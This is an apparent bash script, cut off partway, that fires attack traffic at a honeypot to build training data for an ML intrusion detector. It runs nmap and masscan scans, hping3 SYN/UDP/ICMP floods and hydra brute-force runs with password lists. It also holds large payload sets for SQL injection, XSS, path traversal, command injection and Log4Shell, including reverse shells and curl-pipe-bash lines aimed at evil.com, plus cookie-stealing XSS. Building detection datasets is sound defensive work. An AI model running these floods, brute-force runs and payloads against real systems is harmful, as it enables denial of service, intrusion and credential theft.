#!/bin/bash
# ==============================================================================
# Honeypot ML Training Traffic Generator — Production Grade
# ==============================================================================
# Purpose: Generate mathematically distinct, high-volume behavioral signatures
#          directly targeting each of the 12 detection rules in
#          ai_detection_logic.py to produce the richest possible training dataset.
#
# Each behavior function uses real tools with exhaustive payload variety
# to maximize the diversity of the Random Forest training vectors.
#
# Usage:   bash run_training_attacks.sh [TARGET_IP] [ITERATIONS] [HP_PORT]
# Example: bash run_training_attacks.sh 127.0.0.1 3 8080
#
# SAFETY:  Designed exclusively for localhost or lab environments you own.
# ==============================================================================

TARGET=${1:-127.0.0.1}
ITERATIONS=${2:-1}
HP_PORT=${3:-80}
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
LOG_FILE="/tmp/hp_ml_training_${TIMESTAMP}.log"

# ── Colour codes ───────────────────────────────────────────────────────────────
RED='\033[0;31m'; YELLOW='\033[1;33m'; GREEN='\033[0;32m'
CYAN='\033[0;36m'; BOLD='\033[1m'; NC='\033[0m'

log()  { echo -e "${CYAN}[$(date +%H:%M:%S)]${NC} $*" | tee -a "$LOG_FILE"; }
ok()   { echo -e "${GREEN}[✔]${NC} $*" | tee -a "$LOG_FILE"; }
warn() { echo -e "${YELLOW}[!]${NC} $*" | tee -a "$LOG_FILE"; }
hdr()  { echo -e "\n${BOLD}${RED}╔══ $* ══╗${NC}" | tee -a "$LOG_FILE"; }
skip() { echo -e "${YELLOW}[SKIP]${NC} $1 not found — rule $2 coverage reduced." | tee -a "$LOG_FILE"; }
skipped() { echo -e "${YELLOW}[↷ SKIPPED]${NC} $*" | tee -a "$LOG_FILE"; }

# ── Skip-on-Ctrl+C System ──────────────────────────────────────────────────────
# Pressing Ctrl+C ONCE  → skips the current running command, continues to next.
# Pressing Ctrl+C TWICE (within 1s) → exits the entire script immediately.
CURRENT_CMD_PID=""
_LAST_SIGINT=0

_handle_sigint() {
    local now
    now=$(date +%s)
    if (( now - _LAST_SIGINT <= 1 )); then
        echo -e "\n${RED}[!!] Double Ctrl+C — exiting script entirely.${NC}"
        bg_kill_all
        exit 1
    fi
    _LAST_SIGINT=$now
    if [[ -n "$CURRENT_CMD_PID" ]]; then
        echo -e "\n${YELLOW}[↷ SKIP]${NC} Ctrl+C — skipping current command (PID $CURRENT_CMD_PID)..."
        kill -9 "$CURRENT_CMD_PID" 2>/dev/null
        CURRENT_CMD_PID=""
    fi
}

trap '_handle_sigint' INT

# ── Background job tracker ─────────────────────────────────────────────────────
BG_PIDS=()
bg_kill_all() { for pid in "${BG_PIDS[@]}"; do kill -9 "$pid" 2>/dev/null; done; BG_PIDS=(); }
trap bg_kill_all EXIT TERM

# run_sk <cmd...>
# Runs a command as a tracked background job so Ctrl+C skips it, not exits.
# All long-running foreground commands must use this wrapper.
run_sk() {
    "$@" &>/dev/null &
    CURRENT_CMD_PID=$!
    wait "$CURRENT_CMD_PID" 2>/dev/null
    local exit_code=$?
    CURRENT_CMD_PID=""
    return $exit_code
}

# Run a command in background for N seconds then kill it (flood/timed commands)
timed_bg() {
    local duration=$1; shift
    "$@" &>/dev/null &
    local pid=$!
    CURRENT_CMD_PID=$pid
    BG_PIDS+=("$pid")
    sleep "$duration"
    kill -9 "$pid" 2>/dev/null
    CURRENT_CMD_PID=""
    BG_PIDS=("${BG_PIDS[@]/$pid}")
}

# ── Dependency check ───────────────────────────────────────────────────────────
check_deps() {
    log "Checking tool availability..."
    local missing=0
    for tool in nmap masscan hping3 curl hydra nc wget sqlmap nikto msfvenom; do
        if command -v "$tool" &>/dev/null; then
            echo -e "  ${GREEN}[✔]${NC} $tool"
        else
            echo -e "  ${YELLOW}[-]${NC} $tool (missing — that section will use fallbacks)"
            missing=$((missing+1))
        fi
    done
    [[ $missing -gt 0 ]] && warn "$missing tool(s) missing. Install them for maximum dataset richness."
    echo ""
}

# ==============================================================================
# RULE 1 — PORT_SCAN
# Trigger: weighted_unique_score >= 12.0 OR unique_ports >= 15
#          OR 5+ sequential ports within last 15 connections
# Tools:   nmap (SYN, NULL, FIN, XMAS, ACK, Window, Decoy), masscan
# ==============================================================================
behavior_port_scan() {
    hdr "1/12 — PORT_SCAN (unique port sweep + sequential scan patterns)"

    if command -v nmap &>/dev/null; then
        log "TCP SYN stealth scan — full port range (triggers huge unique port count)..."
        run_sk nmap -sS -p- -T4 --min-rate 3000 "$TARGET"

        log "UDP top-1000 scan (injects UDP_PROBE tags alongside PORT_SCAN)..."
        run_sk nmap -sU --top-ports 1000 -T4 "$TARGET"

        log "NULL / FIN / XMAS evasion scans — exploits TCP flag blindspots..."
        run_sk nmap -sN -p 1-1024 "$TARGET"
        run_sk nmap -sF -p 1-1024 "$TARGET"
        run_sk nmap -sX -p 1-1024 "$TARGET"

        log "ACK scan — firewall rule enumeration (distinct ACK-only packet cadence)..."
        run_sk nmap -sA -p 1-1024 "$TARGET"

        log "Window scan (distinct RST packet analysis fingerprint)..."
        run_sk nmap -sW -p 1-1024 "$TARGET"

        log "Decoy scan — 5 fake source IPs + real (confuses attribution heuristics)..."
        run_sk nmap -D RND:5 -sS -p 80,443,8080,22,21,3306,5432,6379 "$TARGET"

        log "Sequential port sweep — 1-100 in strict order (triggers sequential detection rule)..."
        for port in $(seq 1 100); do
            run_sk nmap -sS -p "$port" -T5 "$TARGET"
        done
    else
        skip "nmap" "PORT_SCAN"
        log "Fallback: nc sequential port sweep (1-100)..."
        for port in $(seq 1 100); do
            run_sk nc -z -w 1 "$TARGET" "$port"
        done
    fi

    if command -v masscan &>/dev/null; then
        log "Masscan volumetric sweep — 10k pps full range (massive unique_ports vector)..."
        run_sk masscan -p0-65535 "$TARGET" --rate=10000 --wait=2

        log "Masscan targeted service blast — 50k pps critical ports..."
        run_sk masscan -p21,22,23,25,53,80,110,143,443,445,1433,3306,3389,5432,5900,6379,8080,27017 \
                "$TARGET" --rate=50000 --wait=2
    else
        skip "masscan" "PORT_SCAN"
    fi

    ok "PORT_SCAN complete — unique port diversity maximized"
}

# ==============================================================================
# RULE 2 — FLOOD_ATTACK
# Trigger: 15 packets in < 1.8 seconds  OR  burst_ratio > 3.0
#          OR syn_count >= 12 AND syn_ratio > 0.85  OR  udp_count >= 25
# Tools:   hping3 (SYN, UDP, ICMP, ACK, fragmented), masscan burst
# ==============================================================================
behavior_flood() {
    hdr "2/12 — FLOOD_ATTACK (SYN, UDP, ICMP, ACK — all flood vectors)"

    if command -v hping3 &>/dev/null; then
        log "SYN flood port 80 — rand-source (pure SYN, syn_ratio → 1.0) [8s]..."
        timed_bg 8 hping3 -S -p 80 --flood --rand-source "$TARGET"

        log "SYN flood port 443 [8s]..."
        timed_bg 8 hping3 -S -p 443 --flood --rand-source "$TARGET"

        log "SYN flood port 22 — SSH (also triggers BRUTE detection context) [5s]..."
        timed_bg 5 hping3 -S -p 22 --flood "$TARGET"

        log "UDP flood port 53 — DNS (ip_udp_count >= 25 trigger) [8s]..."
        timed_bg 8 hping3 --udp -p 53 --flood "$TARGET"

        log "UDP flood port 123 — NTP amplification pattern [5s]..."
        timed_bg 5 hping3 --udp -p 123 --flood "$TARGET"

        log "ICMP flood — saturates ICMP counter [5s]..."
        timed_bg 5 hping3 --icmp --flood "$TARGET"

        log "ACK flood port 80 — bypasses naive SYN-only flood detectors [5s]..."
        timed_bg 5 hping3 -A -p 80 --flood "$TARGET"

        log "Fragmented SYN flood — evasion via IP fragment offset [5s]..."
        timed_bg 5 hping3 -S -p 80 -f --flood "$TARGET"

        log "Slow-rate SYN burst (30 packets, 0.05s apart) — triggers burst_ratio detection..."
        for i in $(seq 1 30); do
            hping3 -S -p $((RANDOM % 65535 + 1)) -c 1 "$TARGET" &>/dev/null
            sleep 0.05
        done

        log "Multi-port SYN storm — fires 50 SYNs in < 1.8s window..."
        for i in $(seq 1 50); do
            hping3 -S -p $((RANDOM % 65535 + 1)) -c 1 "$TARGET" &>/dev/null &
        done
        wait
    else
        skip "hping3" "FLOOD_ATTACK"
        log "Fallback: nc flood simulation (50 rapid TCP connects)..."
        for i in $(seq 1 50); do
            nc -z -w 0 "$TARGET" 80 &>/dev/null &
        done
        wait
    fi

    ok "FLOOD_ATTACK complete — all 4 flood sub-rules fired"
}

# ==============================================================================
# RULE 3 — BRUTE_FORCE
# Trigger: >= 6 auth-port attempts in < 45s  OR  >= 20 attempts in < 600s
#          OR >= 3 distinct auth ports in last 10 connections
# Auth ports: 21,22,23,80,443,445,3389,5900,3306,1433,5432,27017,6379,11211
# Tools:   hydra (SSH, FTP, HTTP, Telnet, RDP, MySQL), nc manual stuffing
# ==============================================================================
behavior_brute_force() {
    hdr "3/12 — BRUTE_FORCE (auth port hammering across 8+ protocols)"

    local PASS_LIST="/tmp/hp_bf_passes_$$.txt"
    local USER_LIST="/tmp/hp_bf_users_$$.txt"

    # Rich wordlists for authentic credential stuffing cadence
    printf 'root\nadmin\nguest\ntest\noperator\npi\nubuntu\nkali\noracle\npostgres\nmongo\nredis\nftp\nnobody\n' > "$USER_LIST"
    printf 'password\n123456\nadmin\nroot\ntoor\nletmein\npassword1\nqwerty\nwelcome\n' > "$PASS_LIST"
    printf 'changeme\ndefault\nmaster\nalpine\npassword123\ntest123\nsecret\nP@ssw0rd\n' >> "$PASS_LIST"
    printf 'admin123\n1q2w3e4r\npassword!\nSummer2023!\nWinter2024!\nCompany123!\n' >> "$PASS_LIST"

    if command -v hydra &>/dev/null; then
        log "SSH brute-force — multi-user (hits port 22 repeatedly)..."
        run_sk hydra -L "$USER_LIST" -P "$PASS_LIST" ssh://"$TARGET" -t 4 -I -e nsr

        log "FTP brute-force (port 21)..."
        run_sk hydra -L "$USER_LIST" -P "$PASS_LIST" ftp://"$TARGET" -t 4 -I -e nsr

        log "HTTP-POST form brute-force (port $HP_PORT)..."
        run_sk hydra -L "$USER_LIST" -P "$PASS_LIST" \
              "http-post-form://$TARGET:$HP_PORT/login:username=^USER^&password=^PASS^:F=Invalid" \
              -t 8 -I

        log "HTTP Basic Auth brute-force (port $HP_PORT)..."
        run_sk hydra -L "$USER_LIST" -P "$PASS_LIST" \
              "http-get://$TARGET:$HP_PORT" -t 8 -I

        log "Telnet brute-force (port 23)..."
        run_sk hydra -l root -P "$PASS_LIST" telnet://"$TARGET" -t 4 -I

        log "MySQL brute-force (port 3306)..."
        run_sk hydra -L "$USER_LIST" -P "$PASS_LIST" mysql://"$TARGET" -t 4 -I

        log "PostgreSQL brute-force (port 5432)..."
        run_sk hydra -l postgres -P "$PASS_LIST" postgres://"$TARGET" -t 4 -I
    else
        skip "hydra" "BRUTE_FORCE"
    fi

    log "Manual nc credential stuffing — 80 attempts across 6 auth ports (triggers 20-attempt rule)..."
    for i in $(seq 1 80); do
        printf "USER admin\r\nPASS pass%d\r\nQUIT\r\n" "$i" | nc -w 1 "$TARGET" "$HP_PORT" &>/dev/null
    done

    log "Multi-auth-port sweep (hits SSH+FTP+Telnet in last 10 connections = 3 distinct auth ports)..."
    for i in $(seq 1 10); do
        nc -z -w 1 "$TARGET" 22  &>/dev/null
        nc -z -w 1 "$TARGET" 21  &>/dev/null
        nc -z -w 1 "$TARGET" 23  &>/dev/null
        nc -z -w 1 "$TARGET" 3306 &>/dev/null
        nc -z -w 1 "$TARGET" 5432 &>/dev/null
        nc -z -w 1 "$TARGET" 6379 &>/dev/null
    done

    rm -f "$PASS_LIST" "$USER_LIST"
    ok "BRUTE_FORCE complete — all 3 sub-rules (6-attempt, 20-attempt, 3-auth-port) fired"
}

# ==============================================================================
# RULE 4 — SQL_INJECTION  (regex_sqli + keyword counting)
# Trigger: sqli_indicators >= 2
#   +2: regex match (UNION SELECT, OR 1=1, WAITFOR, pg_sleep, SLEEP)
#   +1: 'select'+'from' in lower payload
#   +2: 'union'+'select' in lower payload
#   +1: 3+ single quotes or 3+ double quotes
#   +3: WAITFOR DELAY or pg_sleep
# Tools:   curl (GET/POST/Cookie/Header), sqlmap (full automated)
# ==============================================================================
behavior_sqli() {
    hdr "4/12 — SQL_INJECTION (regex + indicator scoring across all injection vectors)"

    local BASE="http://$TARGET:$HP_PORT"

    declare -a PAYLOADS=(
        # Boolean-based (OR 1=1 triggers regex +2)
        "1' OR '1'='1"
        "1' OR '1'='1' --"
        "' OR 1=1 --"
        "admin'--"
        "' OR 'x'='x"
        "1 OR 1=1"
        # UNION-based (UNION SELECT triggers regex +2 and keyword +2)
        "1 UNION SELECT null,username,password FROM users--"
        "1 UNION ALL SELECT null,null,null--"
        "1 UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables--"
        "1 UNION SELECT 1,2,schema_name FROM information_schema.schemata--"
        "0 UNION SELECT null,@@version,null--"
        # Error-based (SELECT+FROM triggers keyword score)
        "1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))--"
        "1 AND (SELECT * FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"
        # Time-based blind (SLEEP/WAITFOR triggers +3 = instant critical score)
        "1' AND SLEEP(5)--"
        "1; WAITFOR DELAY '0:0:5'--"
        "'; SELECT pg_sleep(5)--"
        "1 AND (SELECT * FROM (SELECT(SLEEP(5)))a)--"
        # Stacked queries (semicolons produce quote richness score)
        "1; DROP TABLE users--"
        "1; INSERT INTO users VALUES('hacker','pwned')--"
        "1'; EXEC xp_cmdshell('whoami')--"
        # Encoding bypasses (still caught by keyword matching)
        "%27%20OR%20%271%27%3D%271"
        "1/**/OR/**/1=1"
        "1' /*!50000UNION*/ /*!50000SELECT*/ null,null,null--"
        "1'/**/OR/**/'1'='1"
    )

    log "GET parameter injection (${#PAYLOADS[@]} payloads × 4 params)..."
    for payload in "${PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?id=${payload}"       &>/dev/null
        curl -s -m 3 "$BASE/?user=${payload}"     &>/dev/null
        curl -s -m 3 "$BASE/search?q=${payload}"  &>/dev/null
        curl -s -m 3 "$BASE/api?filter=${payload}" &>/dev/null
    done

    log "POST body injection (JSON + form-encoded)..."
    for payload in "${PAYLOADS[@]}"; do
        curl -s -m 3 -X POST "$BASE/login" \
             -d "username=${payload}&password=test" &>/dev/null
        curl -s -m 3 -X POST "$BASE/api/query" \
             -H "Content-Type: application/json" \
             -d "{\"id\":\"${payload}\"}" &>/dev/null
    done

    log "Cookie-based injection (triggers on X-Forwarded-For and Cookie headers)..."
    for payload in "${PAYLOADS[@]:0:8}"; do
        curl -s -m 3 -H "Cookie: session=${payload}" "$BASE/" &>/dev/null
        curl -s -m 3 -H "X-Forwarded-For: ${payload}" "$BASE/" &>/dev/null
        curl -s -m 3 -H "Referer: http://evil.com/${payload}" "$BASE/" &>/dev/null
    done

    if command -v sqlmap &>/dev/null; then
        log "sqlmap automated SQLi scanner (generates huge payload variety + tool fingerprint)..."
        sqlmap -u "http://$TARGET:$HP_PORT/?id=1" \
               --batch --level=5 --risk=3 \
               --technique=BEUSTQ \
               --tamper=space2comment,between,randomcase \
               --threads=4 \
               &>/dev/null || true
    else
        skip "sqlmap" "SQL_INJECTION"
    fi

    ok "SQL_INJECTION complete — all scoring indicators triggered (regex, keywords, quotes, SLEEP)"
}

# ==============================================================================
# RULE 5 — XSS_ATTACK  (regex_xss + keyword scoring)
# Trigger: xss_indicators >= 2
#   +2: regex match (<script>...</script>, event handlers, svg onload)
#   +2: <script and </script> both present
#   +1: javascript:  in payload
#   +1: onerror / onload / onmouseover in payload
#   +2: data:text/html + base64 in payload
# Tools:   curl (GET/POST/Header), encoded variants
# ==============================================================================
behavior_xss() {
    hdr "5/12 — XSS_ATTACK (reflected, DOM, polyglot, encoded — all indicator paths)"

    local BASE="http://$TARGET:$HP_PORT"

    declare -a XSS_PAYLOADS=(
        # Classic script tags — triggers regex +2 AND keyword +2
        "<script>alert(1)</script>"
        "<script>alert(document.cookie)</script>"
        "<script>eval(String.fromCharCode(88,83,83))</script>"
        "<SCRIPT SRC=//evil.com/xss.js></SCRIPT>"
        # Event handlers — onerror/onload triggers +1 each
        "<img src=x onerror=alert(document.cookie)>"
        "<img src=x onerror=fetch('http://evil.com/?c='+document.cookie)>"
        "<svg onload=alert(1)>"
        "<body onload=alert(1)>"
        "<details open ontoggle=alert(1)>"
        "<input autofocus onfocus=alert(1)>"
        "<video onloadeddata=alert(1)>"
        "<marquee onstart=alert(1)>"
        # javascript: pseudo-protocol — triggers regex +1 keyword
        "javascript:alert(1)"
        "javascript:eval('a=1')"
        "<a href=javascript:alert(1)>click</a>"
        "<iframe src=javascript:alert(1)>"
        # data:text/html+base64 — triggers +2 indicator
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="
        "data:text/html;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+"
        # Double-encoding bypasses (still triggers keyword matching)
        "%3Cscript%3Ealert(1)%3C%2Fscript%3E"
        "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;"
        "<scr<script>ipt>alert(1)</scr</script>ipt>"
        # Polyglots — hit multiple rules simultaneously
        "'\"><script>alert(String.fromCharCode(88,83,83))</script>"
        "--><script>alert(1)</script>"
        "</textarea><script>alert(1)</script>"
        "\"><svg/onload=alert(1)>"
    )

    log "Reflected XSS in GET params (${#XSS_PAYLOADS[@]} payloads × 4 endpoints)..."
    for payload in "${XSS_PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?search=${payload}"   &>/dev/null
        curl -s -m 3 "$BASE/?q=${payload}"         &>/dev/null
        curl -s -m 3 "$BASE/?name=${payload}"      &>/dev/null
        curl -s -m 3 "$BASE/?comment=${payload}"   &>/dev/null
    done

    log "POST-body XSS (stored XSS simulation)..."
    for payload in "${XSS_PAYLOADS[@]}"; do
        curl -s -m 3 -X POST "$BASE/comment" \
             -d "body=${payload}&author=test" &>/dev/null
        curl -s -m 3 -X POST "$BASE/profile" \
             -H "Content-Type: application/json" \
             -d "{\"bio\":\"${payload}\"}" &>/dev/null
    done

    log "Header-injected XSS (Referer, X-Forwarded-Host, User-Agent)..."
    for payload in "${XSS_PAYLOADS[@]:0:8}"; do
        curl -s -m 3 -H "Referer: <script>alert(1)</script>" "$BASE/" &>/dev/null
        curl -s -m 3 -H "X-Forwarded-Host: <script>alert(1)</script>" "$BASE/" &>/dev/null
        curl -s -m 3 -A "<svg onload=alert(1)>" "$BASE/" &>/dev/null
    done

    ok "XSS_ATTACK complete — regex, script tags, event handlers, javascript:, data:HTML all triggered"
}

# ==============================================================================
# RULE 6 — PATH_TRAVERSAL  (regex_path_trav + depth counting)
# Trigger: trav_score >= 2
#   +2: regex match (3+ ../ sequences, /etc/passwd, Windows paths, %00, \x00)
#   +2: 3+ literal ../ OR ..\ in payload
#   +2: 2+ %2e%2e%2f OR %2e%2e/ encodings
#   +3: /etc/passwd OR c:\windows\system32 literally present
# ==============================================================================
behavior_path_traversal() {
    hdr "6/12 — PATH_TRAVERSAL (deep traversals, double-encoding, null-byte, Windows + Linux targets)"

    local BASE="http://$TARGET:$HP_PORT"

    declare -a PT_PAYLOADS=(
        # Linux targets — literal /etc/passwd triggers +3 instantly
        "../../../../etc/passwd"
        "../../../etc/shadow"
        "../../../../etc/hosts"
        "../../../../etc/group"
        "../../../../etc/issue"
        "../../../../proc/self/environ"
        "../../../../proc/self/cmdline"
        "../../../../var/log/auth.log"
        "../../../../var/log/syslog"
        "../../../../root/.ssh/id_rsa"
        # Windows targets (regex supports [A-Za-z]:\ Windows paths)
        "..\\..\\..\\..\Windows\System32\drivers\etc\hosts"
        "..\\..\\..\\..\Windows\repair\SAM"
        "..\\..\\..\\..\Windows\System32\\config\\SAM"
        "..%5C..%5C..%5CWindows%5Csystem.ini"
        # URL-encoded (double-URL, superfluous encoding)
        "..%2F..%2F..%2F..%2Fetc%2Fpasswd"
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
        "%2e%2e/%2e%2e/%2e%2e/etc/passwd"
        "..%252F..%252F..%252Fetc%252Fpasswd"
        "....//....//....//etc/passwd"
        # Null-byte injection (triggers regex \x00 and %00 match)
        "../../../../etc/passwd%00"
        "../../../../etc/passwd%00.jpg"
        "../../../../etc/passwd\x00.php"
        # PHP wrapper (common web app traversal)
        "php://filter/convert.base64-encode/resource=../../../../etc/passwd"
        "php://input"
        "file:///etc/passwd"
        # Deep traversal (3+ sequences confirmed by regex)
        "/var/www/../../etc/passwd"
        "../../../../../../../../../../etc/passwd"
    )

    log "Path traversal in GET params (${#PT_PAYLOADS[@]} payloads × 5 params)..."
    for payload in "${PT_PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?file=${payload}"       &>/dev/null
        curl -s -m 3 "$BASE/?page=${payload}"       &>/dev/null
        curl -s -m 3 "$BASE/?path=${payload}"       &>/dev/null
        curl -s -m 3 "$BASE/?doc=${payload}"        &>/dev/null
        curl -s -m 3 "$BASE/download?f=${payload}"  &>/dev/null
    done

    log "POST body path traversal..."
    for payload in "${PT_PAYLOADS[@]:0:10}"; do
        curl -s -m 3 -X POST "$BASE/read" \
             -d "filename=${payload}" &>/dev/null
    done

    ok "PATH_TRAVERSAL complete — regex, literal strings, encodings, null-bytes, Windows/Linux paths all fired"
}

# ==============================================================================
# RULE 7 — COMMAND_INJECTION  (regex_cmd_inj + manual scoring)
# Trigger: cmd_score >= 2
#   +2: regex match (; rm -rf, | cat /path, `id`, $(whoami) etc.)
#   +2: semicolon/pipe/&&/|| present + known binary (rm, wget, curl, nc, bash, sh)
#   +2: backtick pair OR $( present
# ==============================================================================
behavior_cmd_injection() {
    hdr "7/12 — COMMAND_INJECTION (OOB, pipe, semicolon, backtick, subshell — all scoring paths)"

    local BASE="http://$TARGET:$HP_PORT"

    declare -a CMD_PAYLOADS=(
        # Semicolon + known binary (triggers regex +2 AND manual +2)
        "; whoami"
        "; id"
        "; cat /etc/passwd"
        "; cat /etc/shadow"
        "; rm -rf /tmp/test"
        "; wget http://evil.com/shell.sh -O /tmp/s.sh"
        "; curl http://evil.com/shell.sh | bash"
        "; nc -e /bin/bash evil.com 4444"
        "; bash -i >& /dev/tcp/evil.com/4444 0>&1"
        "; sh -i >& /dev/tcp/evil.com/4444 0>&1"
        "; powershell -enc BASE64PAYLOAD"
        "; cmd.exe /c whoami"
        # Pipe injection (pipe + binary triggers regex)
        "| whoami"
        "| cat /etc/shadow |"
        "| id"
        "| tail /etc/passwd"
        "| grep root /etc/passwd"
        "| awk '{print}' /etc/passwd"
        "| sed 's/a/b/' /etc/hosts"
        # Backtick subshell (triggers +2 from backtick pair)
        "\`whoami\`"
        "\`id\`"
        "\`uname -a\`"
        "\`pwd\`"
        # $() subshell (triggers +2 from $( presence)
        "\$(whoami)"
        "\$(id)"
        "\$(uname -a)"
        "\$(cat /etc/passwd)"
        # && and || chaining (manual scoring path)
        "&& whoami && id"
        "|| curl http://evil.com/shell.sh -o /tmp/s.sh || true"
        # OOB network callbacks
        "; curl http://evil.com/\$(id)"
        "; nslookup evil.com"
        "; ping -c 1 127.0.0.1"
        "1; exec 5<>/dev/tcp/127.0.0.1/9999"
        "\n/bin/sh\n"
    )

    log "Command injection in GET params (${#CMD_PAYLOADS[@]} payloads × 5 params)..."
    for payload in "${CMD_PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?ping=${payload}"  &>/dev/null
        curl -s -m 3 "$BASE/?ip=${payload}"    &>/dev/null
        curl -s -m 3 "$BASE/?host=${payload}"  &>/dev/null
        curl -s -m 3 "$BASE/?cmd=${payload}"   &>/dev/null
        curl -s -m 3 "$BASE/?exec=${payload}"  &>/dev/null
    done

    log "POST command injection (application/x-www-form-urlencoded + JSON)..."
    for payload in "${CMD_PAYLOADS[@]:0:12}"; do
        curl -s -m 3 -X POST "$BASE/ping" \
             -d "target=${payload}" &>/dev/null
        curl -s -m 3 -X POST "$BASE/api/exec" \
             -H "Content-Type: application/json" \
             -d "{\"command\":\"${payload}\"}" &>/dev/null
    done

    ok "COMMAND_INJECTION complete — regex, semicolon+binary, backtick, \$() all scored"
}

# ==============================================================================
# RULE 8 — LOG4J_RCE  (regex_log4j + manual indicator scoring)
# Trigger: log4j_score >= 3
#   +3: regex match (${jndi:...} including obfuscated lower/upper/env variants)
#   +3: ${...} + jndi:/ldap:/rmi:/dns:/iiop: keyword in payload
#   +2: lower:/upper:/sys: obfuscation present inside ${...}
# ==============================================================================
behavior_log4j() {
    hdr "8/12 — LOG4J_RCE (CVE-2021-44228, all JNDI schemes, obfuscated variants, 12 injection headers)"

    local BASE="http://$TARGET:$HP_PORT"

    declare -a LOG4J_PAYLOADS=(
        # Standard JNDI — triggers regex +3 AND keyword +3
        '${jndi:ldap://attacker.com/a}'
        '${jndi:rmi://10.0.0.5:1099/exploit}'
        '${jndi:dns://attacker.com/a}'
        '${jndi:ldaps://attacker.com/a}'
        '${jndi:iiop://attacker.com/a}'
        '${jndi:corba://attacker.com/a}'
        '${jndi:nds://attacker.com/a}'
        '${jndi:nis://attacker.com/a}'
        # Obfuscated (lower: / upper: triggers +2 on top of +3)
        '${${lower:j}ndi:ldap://attacker.com/a}'
        '${${upper:j}ndi:ldap://attacker.com/a}'
        '${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.com/a}'
        '${j${::-n}di:ldap://attacker.com/a}'
        '${jn${lower:d}i:ldap://attacker.com/a}'
        '${${env:NaN:-j}ndi${env:NaN:-:}ldap://attacker.com/a}'
        '${${sys:java.version}ndi:ldap://attacker.com/a}'
        '${${spring:spring.application.name}ndi:ldap://exploit.com/a}'
        # Nested obfuscation (highly obfuscated — tests deep regex)
        '${${lower:${lower:j}}${lower:n}${lower:d}i:ldap://attacker.com/a}'
        '${${upper:j}${upper:n}${upper:d}${upper:i}:ldap://attacker.com/a}'
        # URL-encoded (still decoded and matched)
        '%24%7Bjndi%3Aldap%3A%2F%2Fattacker.com%2Fa%7D'
        '${jndi:ldap://127.0.0.1#attacker.com/a}'
    )

    declare -a HEADERS=(
        "User-Agent"
        "X-Forwarded-For"
        "X-Api-Version"
        "X-Originating-IP"
        "Referer"
        "X-Remote-IP"
        "X-Remote-Addr"
        "CF-Connecting-IP"
        "True-Client-IP"
        "Accept"
        "Authorization"
        "X-Request-ID"
    )

    log "Log4J across ${#HEADERS[@]} injection headers × ${#LOG4J_PAYLOADS[@]} payloads..."
    for payload in "${LOG4J_PAYLOADS[@]}"; do
        for header in "${HEADERS[@]}"; do
            curl -s -m 3 -H "${header}: ${payload}" "$BASE/" &>/dev/null
        done
    done

    log "Log4J in GET/POST params and JSON body..."
    for payload in "${LOG4J_PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?q=${payload}"    &>/dev/null
        curl -s -m 3 "$BASE/?user=${payload}" &>/dev/null
        curl -s -m 3 -X POST "$BASE/api/login" \
             --data "{\"username\":\"${payload}\"}" \
             -H "Content-Type: application/json" &>/dev/null
    done

    ok "LOG4J_RCE complete — all JNDI schemes, obfuscation variants, and 12 headers covered"
}

# ==============================================================================
# RULE 9 — ATTACK_TOOL_FINGERPRINT  (regex_attack_tools + regex_nmap_probes + empty payload scoring)
# Trigger: tool_score >= 2
#   +3: tool name in payload (nmap, masscan, sqlmap, nikto, burp, metasploit...)
#   +3: nmap probe signatures (Trinity.txt.bak, OPTIONS RTSP/1.0, M-SEARCH etc.)
#   +2: >= 5 near-empty payloads (<=4 bytes) on TCP
# ==============================================================================
behavior_tool_fingerprint() {
    hdr "9/12 — ATTACK_TOOL_FINGERPRINT (tool UA strings, Nmap probes, empty payload scoring)"

    if command -v nmap &>/dev/null; then
        log "Nmap full version + script scan (NSE probes embed nmap signatures in payloads)..."
        run_sk nmap -sV -sC -O --version-intensity 9 \
             -p 21,22,23,25,53,80,110,143,443,445,3306,5432,6379,8080,27017 \
             "$TARGET"

        log "Nmap vuln scripts (generates nikto-like probes)..."
        run_sk nmap --script=vuln -p 80,443,8080 "$TARGET"

        log "Nmap http-enum / http-methods / http-headers scripts..."
        run_sk nmap --script=http-enum,http-methods,http-title,http-headers \
             -p 80,8080,443 "$TARGET"

        log "Nmap aggressive scan (-A = version+scripts+traceroute+OS)..."
        run_sk nmap -A -T4 "$TARGET"

        log "Nmap decoy scan (sends spoofed nmap probes from 5 fake IPs)..."
        run_sk nmap -D RND:5 -sS -p 80,443,8080 "$TARGET"

        log "Nmap with RTSP/M-SEARCH probes (triggers regex_nmap_probes +3)..."
        run_sk nmap --script=rtsp-url-brute -p 554 "$TARGET"
        run_sk nmap --script=upnp-info "$TARGET"
    else
        skip "nmap" "ATTACK_TOOL_FINGERPRINT"
    fi

    if command -v nikto &>/dev/null; then
        log "Nikto full scan (embeds 'nikto' in every User-Agent = tool regex +3)..."
        run_sk nikto -h "http://$TARGET:$HP_PORT" -Tuning 123456789abcx -maxtime 60s
    else
        skip "nikto" "ATTACK_TOOL_FINGERPRINT"
        log "Fallback: manual 'Nikto' User-Agent inject..."
        curl -s -m 3 -A "Nikto/2.1.6" "$BASE/" &>/dev/null
    fi

    log "Manual tool name injection in UA headers (triggers regex_attack_tools +3 for each)..."
    local BASE="http://$TARGET:$HP_PORT"
    for tool_name in "nmap" "masscan" "sqlmap" "nikto" "zgrab" "gobuster" "nuclei" \
                     "burpcollaborator" "metasploit" "meterpreter" "cobaltstrike" "havoc" \
                     "shodan" "censys" "openvas" "nessus" "acunetix" "w3af" "zmap" \
                     "dirb" "dirsearch" "ffuf" "wfuzz" "whatweb" "httpx"; do
        curl -s -m 3 -A "${tool_name}/1.0" "$BASE/" &>/dev/null
        curl -s -m 3 -H "X-Scanner: ${tool_name}" "$BASE/" &>/dev/null
    done

    log "Nmap probe byte sequences via nc (triggers regex_nmap_probes +3)..."
    # Nmap Trinity.txt.bak probe (exact byte sequence nmap sends for generic TCP)
